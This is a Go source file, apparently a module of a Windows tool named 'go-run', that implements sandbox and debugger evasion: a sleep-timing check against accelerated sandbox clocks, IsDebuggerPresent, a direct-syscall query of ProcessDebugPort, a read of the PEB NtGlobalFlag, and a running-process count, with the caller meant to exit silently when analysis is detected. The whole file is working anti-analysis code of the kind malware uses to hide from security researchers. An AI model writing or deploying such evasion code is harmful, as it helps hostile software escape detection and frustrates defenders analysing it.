//go:build windows

package evasion

import (
	"go-run/internal/winsys"
	"syscall"
	"time"
	"unsafe"
)

var (
	procIsDebuggerPresent        = modKernel32.NewProc("IsDebuggerPresent")
	procGetTickCount64           = modKernel32.NewProc("GetTickCount64")
	procCreateToolhelp32Snapshot = modKernel32.NewProc("CreateToolhelp32Snapshot")
	procProcess32FirstW          = modKernel32.NewProc("Process32FirstW")
	procProcess32NextW           = modKernel32.NewProc("Process32NextW")
)

type processEntry32W struct {
	dwSize              uint32
	cntUsage            uint32
	th32ProcessID       uint32
	_                   uint32
	th32DefaultHeapID   uintptr
	th32ModuleID        uint32
	cntThreads          uint32
	th32ParentProcessID uint32
	pcPriClassBase      int32
	dwFlags             uint32
	szExeFile           [260]uint16
}

// Check runs all sandbox and debugger detection checks.
// Returns false if the environment appears to be a sandbox, VM, or debugger.
// Exits silently on detection — no error message is shown.
func Check() bool {
	if !timingCheck() {
		return false
	}
	if isDebuggerPresent() {
		return false
	}
	if debugPort() {
		return false
	}
	if processCount() < 30 {
		return false
	}
	return true
}

// timingCheck sleeps 500ms and verifies at least 400ms elapsed.
// Sandbox clocks are often accelerated, causing this check to fail.
func timingCheck() bool {
	t1, _, _ := procGetTickCount64.Call()
	time.Sleep(500 * time.Millisecond)
	t2, _, _ := procGetTickCount64.Call()
	return (t2 - t1) >= 400
}

// isDebuggerPresent checks the standard user-mode debugger flag.
func isDebuggerPresent() bool {
	r, _, _ := procIsDebuggerPresent.Call()
	return r != 0
}

// debugPort checks ProcessDebugPort (class 7) and PEB.NtGlobalFlag (offset 0xBC on x64).
// ProcessDebugPort is a kernel-level handle — cannot be spoofed from user mode.
// NtGlobalFlag bits 0x70 are set by the loader when a debugger is attached;
// many tools that fake IsDebuggerPresent miss this check.
func debugPort() bool {
	var port uintptr
	winsys.DoSyscall(winsys.SSNNtQueryInformationProcess,
		^uintptr(0), // NtCurrentProcess
		7,           // ProcessDebugPort
		uintptr(unsafe.Pointer(&port)),
		unsafe.Sizeof(port),
		0, 0, 0, 0, 0, 0, 0)
	if port != 0 {
		return true
	}

	// Read PEB address via ProcessBasicInformation (class 0)
	var pbi [6]uintptr
	winsys.DoSyscall(winsys.SSNNtQueryInformationProcess,
		^uintptr(0), 0,
		uintptr(unsafe.Pointer(&pbi[0])),
		unsafe.Sizeof(pbi),
		0, 0, 0, 0, 0, 0, 0)
	pebAddr := pbi[1]
	if pebAddr != 0 {
		// PEB.NtGlobalFlag at offset 0xBC on x64.
		// Heap tail/free/validate bits (0x70) are set when launched under a debugger.
		flags := *(*uint32)(unsafe.Pointer(pebAddr + 0xBC))
		if flags&0x70 != 0 {
			return true
		}
	}
	return false
}

// processCount returns the number of running processes.
// Most sandboxes run with very few processes (<30).
func processCount() int {
	const snapProcess = 0x00000002
	snap, _, _ := procCreateToolhelp32Snapshot.Call(snapProcess, 0)
	if snap == 0 || snap == ^uintptr(0) {
		return 999 // fail open — assume real machine
	}
	defer syscall.CloseHandle(syscall.Handle(snap))

	var entry processEntry32W
	entry.dwSize = uint32(unsafe.Sizeof(entry))
	count := 0
	ret, _, _ := procProcess32FirstW.Call(snap, uintptr(unsafe.Pointer(&entry)))
	for ret != 0 {
		count++
		ret, _, _ = procProcess32NextW.Call(snap, uintptr(unsafe.Pointer(&entry)))
	}
	return count
}
